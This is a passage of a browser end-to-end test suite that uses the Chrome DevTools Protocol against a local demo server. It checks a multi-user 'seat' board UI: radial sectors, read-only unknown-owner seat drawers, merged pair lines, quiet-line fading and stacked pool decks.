        rejoinAudit.hasOwnerGate,
        false,
        "rejoin must not render ownership 3-choice gate",
      );
      assert.equal(rejoinAudit.passHidden, false);
      assert.equal(rejoinAudit.confirmHidden, false);
      assert.equal(rejoinAudit.confirmDisabled, false);

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("labels seat owners by name on shared lines and enforces read-only unknown-owner guards on off-computer null-user seats (#1134)", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          const RealWS = window.WebSocket;
          window.WebSocket = class extends RealWS {
            send(frame) {
              try {
                const m = JSON.parse(frame);
                if (m.follow === "board.follow") ${BOARD_FOLLOWED}
              } catch {}
              super.send(frame);
            }
          };
          window.__pushBoard = (event) =>
            window.__board.ws.dispatchEvent(
              new MessageEvent("message", {
                data: JSON.stringify({ type: "event", id: window.__board.id, event }),
              }),
            );
        })();`,
      });

      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1440,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && window.__board?.syncedLines?.["team-line"] === true && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("team-line");
      await cdp.waitFor(
        "document.querySelector('#territory-graph [data-seat=\"sam-core\"]') !== null",
      );

      // 3-person proportional radial sectors on team-line: divider rays, 2 collaborator medallions,
      // 4 cross-user open-gate airlocks, zero legacy .t-zone boxes, and zero overlapping seat cards
      const radial3Audit = await cdp.eval<{
        rayCount: number;
        hubCount: number;
        zoneCount: number;
        fopUsers: string[];
        airlockCount: number;
        overlapPairs: string[];
      }>(`(() => {
        const g = document.getElementById("territory-graph");
        const nodes = Array.from(g.querySelectorAll(".t-node[data-seat]")).map((el) => {
          const r = el.getBoundingClientRect();
          return { name: el.getAttribute("data-seat") ?? "", x: r.left, y: r.top, w: r.width, h: r.height };
        });
        const overlapPairs = [];
        for (let i = 0; i < nodes.length; i++) {
          for (let j = i + 1; j < nodes.length; j++) {
            const a = nodes[i];
            const b = nodes[j];
            if (a.x < b.x + b.w - 1 && a.x + a.w > b.x + 1 && a.y < b.y + b.h - 1 && a.y + a.h > b.y + 1) {
              overlapPairs.push(a.name + "<->" + b.name);
            }
          }
        }
        return {
          rayCount: g.querySelectorAll(".t-trust-axis.is-y-split .t-membrane-line").length,
          hubCount: g.querySelectorAll(".t-trust-axis.is-y-split .t-membrane-hub").length,
          zoneCount: g.querySelectorAll(".t-zone").length,
          fopUsers: Array.from(g.querySelectorAll("[data-foreign-operator]"))
            .map((el) => el.getAttribute("data-foreign-operator") ?? "")
            .sort(),
          airlockCount: g.querySelectorAll(".t-airlock[data-airlock]").length,
          overlapPairs,
        };
      })()`);
      assert.equal(radial3Audit.rayCount, 3, "3-person team-line renders 3 radial divider rays");
      assert.equal(radial3Audit.hubCount, 1, "radial junction hub circle renders");
      assert.equal(radial3Audit.zoneCount, 0, "frameless radial view suppresses legacy zone boxes");
      assert.deepEqual(radial3Audit.fopUsers, ["lan:mia", "lan:sam"]);
      assert.ok(
        radial3Audit.airlockCount >= 4,
        `expected >= 4 cross-user airlocks on team-line, got ${radial3Audit.airlockCount}`,
      );
      assert.deepEqual(radial3Audit.overlapPairs, [], "radial seat cards must not overlap");

      await cdp.screenshot("radial-3person-team-line");

      // Drag a collaborator medallion (`lan:sam`) smoothly in place and verify its offset persists
      const fopBefore = await cdp.eval<{ x: number; y: number }>(`(() => {
        const el = document.querySelector('#territory-graph [data-foreign-operator="lan:sam"]');
        const r = el.getBoundingClientRect();
        return { x: Math.round(r.left + r.width / 2), y: Math.round(r.top + r.height / 2) };
      })()`);
      await cdp.send("Input.dispatchMouseEvent", {
        type: "mouseMoved",
        x: fopBefore.x,
        y: fopBefore.y,
      });
      await cdp.send("Input.dispatchMouseEvent", {
        type: "mousePressed",
        x: fopBefore.x,
        y: fopBefore.y,
        button: "left",
        clickCount: 1,
      });
      for (let step = 1; step <= 6; step++) {
        await cdp.send("Input.dispatchMouseEvent", {
          type: "mouseMoved",
          x: Math.round(fopBefore.x + (36 * step) / 6),
          y: Math.round(fopBefore.y - (24 * step) / 6),
          buttons: 1,
        });
      }
      await cdp.send("Input.dispatchMouseEvent", {
        type: "mouseReleased",
        x: fopBefore.x + 36,
        y: fopBefore.y - 24,
        button: "left",
        clickCount: 1,
      });
      await cdp.waitFor(
        `(() => {
          const el = document.querySelector('#territory-graph [data-foreign-operator="lan:sam"]');
          if (!el) return false;
          const r = el.getBoundingClientRect();
          const cx = Math.round(r.left + r.width / 2);
          const cy = Math.round(r.top + r.height / 2);
          return Math.abs(cx - ${fopBefore.x}) >= 18 || Math.abs(cy - ${fopBefore.y}) >= 12;
        })()`,
      );

      await cdp.eval(`window.__pushBoard({
        type: "status",
        line: "team-line",
        status: {
          seat: "mystery-off",
          user: null,
          device_name: null,
          remote_reason: "offline",
          state: "blocked",
          waiting_for: "Approve unknown-owner command",
          instance: "m-1",
        },
      })`);
      await cdp.waitFor(
        "document.querySelector('#territory-graph [data-seat=\"mystery-off\"]') !== null",
      );

      const boardAudit = await cdp.eval<{
        ownCardText: string;
        collabCardText: string;
        unknownCardText: string;
        unknownSeatOwnerAttr: string;
        rayCount4: number;
        fopUsers4: string[];
        unknownMedallionLabel: string;
        unknownMedallionClass: string;
        hasSec62Private: boolean;
        mysteryInNeeds: boolean;
      }>(`(() => {
        const g = document.getElementById("territory-graph");
        const txt = (seat) => g.querySelector('[data-seat="' + seat + '"]')?.textContent ?? "";
        const dock = document.getElementById("triage-dock")?.textContent ?? "";
        const pill = document.getElementById("needs-pill")?.textContent ?? "";
        const unkFop = g.querySelector('[data-foreign-operator="unknown"]');
        return {
          ownCardText: txt("pm"),
          collabCardText: txt("sam-core"),
          unknownCardText: txt("mystery-off"),
          unknownSeatOwnerAttr: g.querySelector('[data-seat="mystery-off"]')?.getAttribute("data-seat-owner") ?? "",
          rayCount4: g.querySelectorAll(".t-trust-axis.is-y-split .t-membrane-line").length,
          fopUsers4: Array.from(g.querySelectorAll("[data-foreign-operator]"))
            .map((el) => el.getAttribute("data-foreign-operator") ?? "")
            .sort(),
          unknownMedallionLabel: unkFop?.querySelector(".t-fop-label")?.textContent?.trim() ?? "",
          unknownMedallionClass: unkFop?.getAttribute("class") ?? "",
          hasSec62Private: (txt("sam-core") + txt("mystery-off")).includes("§6.2"),
          mysteryInNeeds: dock.includes("mystery-off") || pill.includes("mystery-off"),
        };
      })()`);
      assert.match(boardAudit.ownCardText, /alice/i, boardAudit.ownCardText);
      assert.match(boardAudit.collabCardText, /sam/i, boardAudit.collabCardText);
      assert.match(boardAudit.unknownCardText, /unknown/i, boardAudit.unknownCardText);
      assert.equal(boardAudit.unknownSeatOwnerAttr, "unknown");
      assert.equal(
        boardAudit.rayCount4,
        4,
        "injecting unknown-owner sector expands team-line to 4 radial divider rays",
      );
      assert.deepEqual(boardAudit.fopUsers4, ["lan:mia", "lan:sam", "unknown"]);
      assert.equal(boardAudit.unknownMedallionLabel, "UNKNOWN");
      assert.ok(boardAudit.unknownMedallionClass.includes("is-unknown"));
      assert.equal(
        boardAudit.hasSec62Private,
        false,
        "cards must not mention invisible §6.2 seats",
      );
      assert.equal(
        boardAudit.mysteryInNeeds,
        false,
        "blocked unknown-owner off-computer seat must be excluded from Needs you",
      );

      await cdp.screenshot("radial-4person-with-unknown");

      // Open mystery-off Seat Drawer -> explicit Owner: unknown pill, zero local mutations, disabled composer
      await cdp.clickReal('#territory-graph [data-seat="mystery-off"]');
      await cdp.waitFor('!document.getElementById("seat-drawer").hidden');
      const drawerAudit = await cdp.eval<{
        ownerAttr: string;
        ownerText: string;
        describeHidden: boolean;
        actionButtons: string[];
        composeDisabled: boolean;
        composeHint: string;
      }>(`(() => {
        const pill = document.querySelector("#drawer-health-sec [data-seat-owner]");
        return {
          ownerAttr: pill?.getAttribute("data-seat-owner") ?? "",
          ownerText: pill?.textContent?.trim() ?? "",
          describeHidden: Boolean(document.getElementById("drawer-describe-sec")?.hidden),
          actionButtons: Array.from(document.querySelectorAll("#drawer-actions button")).map((b) => b.textContent.trim()),
          composeDisabled: Boolean(document.getElementById("drawer-compose-input")?.disabled),
          composeHint: document.getElementById("drawer-compose-hint")?.textContent?.trim() ?? "",
        };
      })()`);
      assert.equal(drawerAudit.ownerAttr, "unknown");
      assert.equal(drawerAudit.ownerText, "Owner: unknown");
      assert.equal(drawerAudit.describeHidden, true);
      for (const forbidden of ["Start", "Stop", "Clear", "Change session", "Remove", "Enter"]) {
        assert.equal(
          drawerAudit.actionButtons.some((lbl) => lbl.includes(forbidden)),
          false,
          `unknown-owner drawer must not expose ${forbidden}: ${drawerAudit.actionButtons.join(", ")}`,
        );
      }
      assert.equal(drawerAudit.composeDisabled, true);
      assert.match(drawerAudit.composeHint, /owner is unknown/i);

      await cdp.screenshot("owner-attribution-unknown-drawer");

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("draws one merged line per seat pair, keeps routine pairs quiet at rest with a summary sentence, and reveals them on hover or selection (#1149)", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          const Real = window.WebSocket;
          window.__logStreams = [];
          window.WebSocket = class extends Real {
            send(frame) {
              try {
                const m = JSON.parse(frame);
                if (m.follow === "board.follow") ${BOARD_FOLLOWED}
                if (m.follow === "log.follow") {
                  window.__logStreams.push({ ws: this, id: m.id, line: m.line });
                }
              } catch {}
              super.send(frame);
            }
          };
          window.__push = (event) => window.__board.ws.dispatchEvent(new MessageEvent("message", {
            data: JSON.stringify({ type: "event", id: window.__board.id, event }),
          }));
          window.__pushLog = (line, record) => {
            for (const s of window.__logStreams) {
              if (s.line === line) {
                s.ws.dispatchEvent(new MessageEvent("message", {
                  data: JSON.stringify({ type: "event", id: s.id, event: { event: "log", record } }),
                }));
              }
            }
          };
        })();`,
      });

      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1440,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );

      // 1. Mesh line `default`: restore @gamma if an earlier test removed it and push fresh live
      //    traffic in BOTH directions (alpha -> beta and beta -> alpha) so the test is immune to
      //    suite wall-clock aging while proving bidirectional flights share a single line.
      await cdp.chooseLine("default");
      await cdp.waitFor(
        'document.querySelector(\'#territory-graph [data-seat="alpha"]\') !== null && window.__board?.syncedLines?.["default"] === true && window.__logStreams.some((s) => s.line === "default")',
      );
      await cdp.eval(`(() => {
        window.__push(${JSON.stringify({
          type: "status",
          line: "default",
          status: {
            seat: "gamma",
            state: "stopped",
            host: "codex",
            account: "~/.codex",
            instance: null,
            user: "alice",
            reply_blocked: "declared",
            signals: {},
          },
        })});
        const nowIso = new Date().toISOString();
        window.__pushLog("default", {
          type: "accepted",
          ts: nowIso,
          from: { kind: "seat", name: "alpha" },
          subject: "seat.beta",
          message_id: "01JF1149LIVE00000000000001",
        });
        window.__pushLog("default", {
          type: "accepted",
          ts: nowIso,
          from: { kind: "seat", name: "beta" },
          subject: "seat.alpha",
          message_id: "01JF1149LIVE00000000000002",
        });
      })()`);
      await cdp.waitFor(
        'document.querySelector(\'#territory-graph .t-pair-group[data-pair="alpha|beta"][data-at-rest="1"]\') !== null && document.querySelector(\'#territory-graph .t-pair-group[data-pair="beta|gamma"]\') !== null && !document.getElementById("board-rest-note").hidden',
      );

      const meshAudit = await cdp.eval<{
        pairKeys: string[];
        uniqueCount: number;
        abOpacity: number;
        abSymmetry: string;
        bgOpacity: number;
        bgSymmetry: string;
        bgPipText: string;
        agOpacity: number;
        restNote: string;
        noteOverlapsJump: boolean;
      }>(`(() => {
        const groups = [...document.querySelectorAll("#territory-graph .t-pair-group")];
        const pairKeys = groups.map((g) => g.getAttribute("data-pair") ?? "");
        const edgeOf = (k) => document.querySelector('#territory-graph .t-pair-edge[data-pair="' + k + '"]');
        const groupOf = (k) => document.querySelector('#territory-graph .t-pair-group[data-pair="' + k + '"]');
        const note = document.getElementById("board-rest-note");
        const jump = document.getElementById("skydive-pill");
        const nr = note.getBoundingClientRect();
        const jr = jump.getBoundingClientRect();
        const noteOverlapsJump =
          nr.width > 0 &&
          jr.width > 0 &&
          nr.left < jr.right &&
          nr.right > jr.left &&
          nr.top < jr.bottom &&
          nr.bottom > jr.top;
        return {
          pairKeys,
          uniqueCount: new Set(pairKeys).size,
          abOpacity: Number(getComputedStyle(edgeOf("alpha|beta")).opacity),
          abSymmetry: groupOf("alpha|beta")?.getAttribute("data-symmetry") ?? "",
          bgOpacity: Number(getComputedStyle(edgeOf("beta|gamma")).opacity),
          bgSymmetry: groupOf("beta|gamma")?.getAttribute("data-symmetry") ?? "",
          bgPipText: (document.querySelector('#territory-graph [data-asym-pip="beta|gamma"]')?.textContent ?? "").trim(),
          agOpacity: Number(getComputedStyle(edgeOf("alpha|gamma")).opacity),
          restNote: (note.textContent ?? "").trim(),
          noteOverlapsJump,
        };
      })()`);

      assert.equal(
        meshAudit.pairKeys.length,
        meshAudit.uniqueCount,
        `must never draw two lines for the same pair: ${JSON.stringify(meshAudit.pairKeys)}`,
      );
      assert.equal(meshAudit.abSymmetry, "both_wake");
      assert.ok(meshAudit.abOpacity > 0.25, "active alpha|beta pair is visible at rest");
      assert.equal(meshAudit.bgSymmetry, "one_way_refused");
      assert.equal(meshAudit.bgPipText, "1 refused");
      assert.ok(meshAudit.bgOpacity > 0.5, "refused beta|gamma pair is visible at rest");
      assert.equal(meshAudit.agOpacity, 0, "idle mutual alpha|gamma pair stays quiet at rest");
      assert.match(meshAudit.restNote, /Your seats may write to each other/);
      assert.equal(
        meshAudit.noteOverlapsJump,
        false,
        "#board-rest-note must stay clear of #skydive-pill",
      );
      await cdp.screenshot("1149-default-rest");

      // Hovering @alpha reveals its quiet allowed line alpha|gamma
      const alphaPt = await cdp.eval<{ x: number; y: number }>(`(() => {
        const box = document.querySelector('#territory-graph [data-seat="alpha"] > .t-node-box');
        const r = box.getBoundingClientRect();
        return { x: Math.round(r.left + r.width * 0.4), y: Math.round(r.top + r.height * 0.5) };
      })()`);
      await cdp.send("Input.dispatchMouseEvent", { type: "mouseMoved", ...alphaPt });
      await cdp.waitFor(
        "Number(getComputedStyle(document.querySelector('#territory-graph .t-pair-edge[data-pair=\"alpha|gamma\"]')).opacity) > 0.7",
      );
      await cdp.screenshot("1149-default-hover");

      // Hovering the asymmetric beta|gamma midpoint badge reports both directions' rules and 'none in the messages loaded here'
      const pipPt = await cdp.eval<{ x: number; y: number }>(`(() => {
        const pip = document.querySelector('#territory-graph [data-asym-pip="beta|gamma"]');
        const r = pip.getBoundingClientRect();
        return { x: Math.round(r.left + r.width / 2), y: Math.round(r.top + r.height / 2) };
      })()`);
      await cdp.send("Input.dispatchMouseEvent", { type: "mouseMoved", ...pipPt });
      await cdp.waitFor(
        '!document.getElementById("canvas-tooltip").hidden && (document.getElementById("canvas-tooltip").textContent ?? "").includes("refused by rule")',
      );
      const asymTip = await cdp.eval<string>(
        'document.getElementById("canvas-tooltip").textContent ?? ""',
      );
      assert.match(asymTip, /@gamma → @beta: allowed, wakes/);
      assert.match(asymTip, /@beta → @gamma: refused by rule/);
      assert.match(asymTip, /Written: none in the messages loaded here/);

      // 2. Federated multi-user line `team-line`: single merged cross-user lines across membrane, zero duplicate pairs
      await cdp.chooseLine("team-line");
      await cdp.waitFor(
        'document.querySelector(\'#territory-graph .t-pair-group[data-pair="pm|sam-core"][data-written="3"]\') !== null && document.querySelector(\'#territory-graph .t-pair-group[data-pair="mia-docs|pm"]\') !== null',
      );
      const teamAudit = await cdp.eval<{
        pairKeys: string[];
        uniqueCount: number;
        samSymmetry: string;
        miaDocsAtRest: string;
        miaDocsWritten: string;
        designPmAtRest: string;
      }>(`(() => {
        const groups = [...document.querySelectorAll("#territory-graph .t-pair-group")];
        const pairKeys = groups.map((g) => g.getAttribute("data-pair") ?? "");
        const groupOf = (k) => document.querySelector('#territory-graph .t-pair-group[data-pair="' + k + '"]');
        return {
          pairKeys,
          uniqueCount: new Set(pairKeys).size,
          samSymmetry: groupOf("pm|sam-core")?.getAttribute("data-symmetry") ?? "",
          miaDocsAtRest: groupOf("mia-docs|pm")?.getAttribute("data-at-rest") ?? "",
          miaDocsWritten: groupOf("mia-docs|pm")?.getAttribute("data-written") ?? "",
          designPmAtRest: groupOf("design|pm")?.getAttribute("data-at-rest") ?? "",
        };
      })()`);
      assert.equal(teamAudit.pairKeys.length, teamAudit.uniqueCount);
      assert.equal(teamAudit.samSymmetry, "both_passive");
      assert.equal(
        teamAudit.miaDocsAtRest,
        "1",
        "opened cross-user pair mia-docs|pm is shown at rest even before any message is written",
      );
      assert.equal(teamAudit.miaDocsWritten, "0");
      assert.equal(
        teamAudit.designPmAtRest,
        "0",
        "idle own-seat pair design|pm stays quiet at rest",
      );
      await cdp.screenshot("1149-team-rest");

      // 3. 18-seat multi-device `scale-fleet`: zero duplicate pair keys and calm at-rest summary
      await cdp.chooseLine("scale-fleet");
      await cdp.waitFor(
        'document.querySelector(\'#territory-graph [data-seat="dispatch"]\') !== null && !document.getElementById("board-rest-note").hidden',
      );
      const scalePairs = await cdp.eval<string[]>(
        '[...document.querySelectorAll("#territory-graph .t-pair-group")].map((g) => g.getAttribute("data-pair") ?? "")',
      );
      assert.equal(scalePairs.length, new Set(scalePairs).size);
      await cdp.screenshot("1149-scale-fleet-rest");

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("fades a quiet line to opacity 0 and pointer-events none even when it also carries is-live or is-active-now (#1286)", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          const Real = window.WebSocket;
          const RealFetch = window.fetch.bind(window);
          window.WebSocket = class extends Real {
            send(frame) {
              try {
                const m = JSON.parse(frame);
                if (m.follow === "board.follow") ${BOARD_FOLLOWED}
              } catch {}
              super.send(frame);
            }
          };
          window.__push = (event) => window.__board.ws.dispatchEvent(new MessageEvent("message", {
            data: JSON.stringify({ type: "event", id: window.__board.id, event }),
          }));
          // Shift default-line msg.get timestamps back 6 minutes so alpha <-> beta (seeded at 9m
          // ago) is 15m old (quietMs = 5m > 6s fade), while @alpha / @beta working naturally
          // assigns BOTH .is-live and .is-quiet to __person__|alpha and alpha|beta.
          window.fetch = async (input, init) => {
            const res = await RealFetch(input, init);
            const url = typeof input === "string" ? input : input instanceof Request ? input.url : String(input);
            if ((url === "api" || url.endsWith("/api")) && init?.body) {
              try {
                const body = JSON.parse(String(init.body));
                if (body.op === "msg.get" && body.line === "default") {
                  const data = await res.clone().json();
                  if (data?.ok && data.result && typeof data.result.ts === "string") {
                    data.result.ts = new Date(Date.parse(data.result.ts) - 6 * 60_000).toISOString();
                    return new Response(JSON.stringify(data), {
                      status: res.status,
                      headers: res.headers,
                    });
                  }
                }
              } catch {}
            }
            return res;
          };
        })();`,
      });

      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1440,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("default");
      await cdp.waitFor(
        'document.querySelector(\'#territory-graph [data-seat="alpha"]\') !== null && window.__board?.syncedLines?.["default"] === true',
      );
      await cdp.eval(
        `window.__push(${JSON.stringify({
          type: "status",
          line: "default",
          status: {
            seat: "beta",
            state: "working",
            host: "claude-code",
            account: "~/.claude",
            instance: "inst-beta-1286",
            user: "alice",
            signals: {},
          },
        })})`,
      );
      await cdp.waitFor(
        "document.querySelector('#territory-graph .t-pair-edge[data-pair=\"alpha|beta\"].is-live.is-quiet') !== null",
      );

      // 1. Real board render: alpha|beta naturally carries both .is-live and .is-quiet after 14 min
      const naturalQuietLive = await cdp.eval<{
        classes: string;
        opacity: number;
        pointerEvents: string;
        hitPointerEvents: string;
      }>(`(() => {
        const edge = document.querySelector('#territory-graph .t-pair-edge[data-pair="alpha|beta"]');
        const hit = document.querySelector('#territory-graph .t-pair-group[data-pair="alpha|beta"] .t-pair-hit');
        const cs = getComputedStyle(edge);
        return {
          classes: edge.getAttribute("class") ?? "",
          opacity: Number(cs.opacity),
          pointerEvents: cs.pointerEvents,
          hitPointerEvents: hit ? getComputedStyle(hit).pointerEvents : "",
        };
      })()`);
      assert.match(naturalQuietLive.classes, /\bis-live\b/);
      assert.match(naturalQuietLive.classes, /\bis-quiet\b/);
      assert.equal(
        naturalQuietLive.opacity,
        0,
        `quiet+live line must compute opacity 0, got ${naturalQuietLive.opacity} (${naturalQuietLive.classes})`,
      );
      assert.equal(naturalQuietLive.pointerEvents, "none");
      assert.equal(
        naturalQuietLive.hitPointerEvents,
        "none",
        "quiet pair hit target must not intercept pointer events in empty space",
      );

      // 2. Hovering an unrelated seat (@gamma) must NOT resurrect the faded quiet line to 0.04,
      //    while hovering @alpha itself reveals @alpha's allowed line cleanly.
      const gammaBox = await cdp.eval<{ x: number; y: number } | null>(`(() => {
        const box = document.querySelector('#territory-graph [data-seat="gamma"] > .t-node-box');
        if (!box) return null;
        const r = box.getBoundingClientRect();
        return { x: Math.round(r.left + r.width * 0.4), y: Math.round(r.top + r.height * 0.5) };
      })()`);
      if (gammaBox !== null) {
        await cdp.send("Input.dispatchMouseEvent", { type: "mouseMoved", ...gammaBox });
        const duringOtherHover = await cdp.eval<number>(
          "Number(getComputedStyle(document.querySelector('#territory-graph .t-pair-edge[data-pair=\"alpha|beta\"]')).opacity)",
        );
        assert.equal(
          duringOtherHover,
          0,
          "hovering an unrelated seat must keep faded quiet lines at opacity 0",
        );
      }
      const alphaBox = await cdp.eval<{ x: number; y: number }>(`(() => {
        const box = document.querySelector('#territory-graph [data-seat="alpha"] > .t-node-box');
        const r = box.getBoundingClientRect();
        return { x: Math.round(r.left + r.width * 0.4), y: Math.round(r.top + r.height * 0.5) };
      })()`);
      await cdp.send("Input.dispatchMouseEvent", { type: "mouseMoved", ...alphaBox });
      await cdp.waitFor(
        "Number(getComputedStyle(document.querySelector('#territory-graph .t-pair-edge[data-pair=\"alpha|beta\"]')).opacity) > 0.8",
      );
      await cdp.send("Input.dispatchMouseEvent", { type: "mouseMoved", x: 4, y: 4 });
      await cdp.waitFor(
        "Number(getComputedStyle(document.querySelector('#territory-graph .t-pair-edge[data-pair=\"alpha|beta\"]')).opacity) === 0",
      );

      // 3. Direct modifier matrix + mid-fade interpolation check on .t-flow.t-pair-edge:
      //    both `is-live + is-quiet` and `is-active-now + is-quiet` (and cross-user / cond / carrying)
      //    interpolate downward at -3s and settle at 0 / pointer-events: none past 6s.
      const matrix = await cdp.eval<{
        liveMid: number;
        liveEnd: number;
        livePe: string;
        activeMid: number;
        activeEnd: number;
        activePe: string;
        crossLiveEnd: number;
        condEnd: number;
        carryingEnd: number;
      }>(`(() => {
        const edge = document.querySelector('#territory-graph .t-pair-edge[data-pair="alpha|beta"]');
        const measure = (cls, delayMs) => {
          edge.setAttribute("class", cls);
          edge.style.setProperty("animation-delay", delayMs + "ms");
          // Force animation restart with new class/delay
          edge.style.setProperty("animation-name", "none");
          void edge.getBoundingClientRect();
          edge.style.removeProperty("animation-name");
          const cs = getComputedStyle(edge);
          return { opacity: Number(cs.opacity), pe: cs.pointerEvents };
        };
        const liveMid = measure("t-flow t-pair-edge is-both-wake is-live is-quiet", -3000);
        const liveEnd = measure("t-flow t-pair-edge is-both-wake is-live is-quiet", -7000);
        const activeMid = measure("t-flow t-pair-edge is-both-wake is-active-now is-quiet", -3000);
        const activeEnd = measure("t-flow t-pair-edge is-both-wake is-active-now is-quiet", -7000);
        const crossLiveEnd = measure("t-flow t-pair-edge is-both-wake is-cross-user is-live is-quiet", -7000);
        const condEnd = measure("t-flow t-pair-edge is-both-wake is-cond is-quiet", -7000);
        const carryingEnd = measure("t-flow t-pair-edge is-both-wake is-carrying is-quiet", -7000);
        return {
          liveMid: liveMid.opacity,
          liveEnd: liveEnd.opacity,
          livePe: liveEnd.pe,
          activeMid: activeMid.opacity,
          activeEnd: activeEnd.opacity,
          activePe: activeEnd.pe,
          crossLiveEnd: crossLiveEnd.opacity,
          condEnd: condEnd.opacity,
          carryingEnd: carryingEnd.opacity,
        };
      })()`);
      assert.ok(
        matrix.liveMid > 0.2 && matrix.liveMid < 0.68,
        `expected is-live+is-quiet at -3s to be mid-fade from 0.84 -> 0, got ${matrix.liveMid}`,
      );
      assert.equal(matrix.liveEnd, 0);
      assert.equal(matrix.livePe, "none");
      assert.ok(
        matrix.activeMid > 0.15 && matrix.activeMid < 0.6,
        `expected is-active-now+is-quiet at -3s to be mid-fade from 0.72 -> 0, got ${matrix.activeMid}`,
      );
      assert.equal(matrix.activeEnd, 0);
      assert.equal(matrix.activePe, "none");
      assert.equal(matrix.crossLiveEnd, 0);
      assert.equal(matrix.condEnd, 0);
      assert.equal(matrix.carryingEnd, 0);

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("renders 166x54 stacked pool decks on scale-fleet, expands with non-overlapping header fold chip, and folds all back cleanly (#1268)", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor('document.getElementById("line-select").options.length > 0');
      await cdp.chooseLine("scale-fleet");
      await cdp.waitFor(
        'document.querySelectorAll("#territory-graph .t-pool").length === 2 && document.querySelector(\'#territory-graph .t-rescue-flame[data-ephemeral-seat="indexer"]\') !== null',
      );

      const restMetrics = await cdp.eval<{
        poolSizes: string[];
        poolCircles: number;
        indexerBox: string;
        flameIsSibling: boolean;
        foldAllHidden: boolean;
      }>(`(() => {
        const pools = [...document.querySelectorAll("#territory-graph .t-pool")];
        const indexerNode = document.querySelector('#territory-graph .t-node[data-seat="indexer"]');
        const indexerRect = indexerNode?.querySelector(".t-node-box");
        const flame = document.querySelector('#territory-graph .t-rescue-flame[data-ephemeral-seat="indexer"]');
        return {
          poolSizes: pools.map((p) => {
            const b = p.querySelector(".t-pool-box");
            return (b?.getAttribute("width") ?? "") + "x" + (b?.getAttribute("height") ?? "");
          }),
          poolCircles: pools.reduce((n, p) => n + p.querySelectorAll(".t-pool-ring, .t-pool-ring-outer, circle:not([class^='t-dot-'])").length, 0),
          indexerBox: (indexerRect?.getAttribute("width") ?? "") + "x" + (indexerRect?.getAttribute("height") ?? ""),
          flameIsSibling: Boolean(flame && indexerNode && flame.parentElement === indexerNode.parentElement && !indexerNode.contains(flame)),
          foldAllHidden: document.querySelector("#canvas-meta .pool-collapse-pill") === null,
        };
      })()`);
      assert.deepEqual(restMetrics.poolSizes, ["166x54", "166x54"]);
      assert.equal(restMetrics.poolCircles, 0);
      assert.equal(restMetrics.indexerBox, "166x54");
      assert.equal(restMetrics.flameIsSibling, true);
      assert.equal(restMetrics.foldAllHidden, true);

      // Expand first pool via real pointer click and verify local fold chip never overlaps device name or tag
      await cdp.clickReal('#territory-graph .t-pool[data-pool-key*="worker-"]');
      await cdp.waitFor(
        'document.querySelector(\'#territory-graph .t-node[data-seat="worker-1"]\') !== null && document.querySelectorAll("#territory-graph .t-encl-fold-btn").length === 1',
      );
      const headerCheck = await cdp.eval<{
        overlapsName: boolean;
        overlapsTag: boolean;
        foldLabel: string;
        foldAllHiddenWithOne: boolean;
      }>(`(() => {
        const foldBtn = document.querySelector("#territory-graph .t-encl-fold-btn");
        const encl = foldBtn?.closest(".t-encl-group");
        const nameEl = encl?.querySelector(".t-encl-name");
        const tagEl = encl?.querySelector(".t-encl-tag");
        const fr = foldBtn.getBoundingClientRect();
        const nr = nameEl.getBoundingClientRect();
        const tr = tagEl.getBoundingClientRect();
        const hit = (a, b) => a.left < b.right && a.right > b.left && a.top < b.bottom && a.bottom > b.top;
        return {
          overlapsName: hit(fr, nr),
          overlapsTag: hit(fr, tr),
          foldLabel: foldBtn.querySelector(".t-encl-fold-txt")?.textContent?.trim() ?? "",
          foldAllHiddenWithOne: document.querySelector("#canvas-meta .pool-collapse-pill") === null,
        };
      })()`);
      assert.equal(
        headerCheck.overlapsName,
        false,
        "header fold chip must not overlap .t-encl-name",
      );
      assert.equal(headerCheck.overlapsTag, false, "header fold chip must not overlap .t-encl-tag");
      assert.equal(headerCheck.foldLabel, "Fold worker-*");
      assert.equal(headerCheck.foldAllHiddenWithOne, true);

      // Expand second pool so Fold all (2) appears, then fold all back into compact stacked decks
      await cdp.clickReal('#territory-graph .t-pool[data-pool-key*="qa-"]');
      await cdp.waitFor(
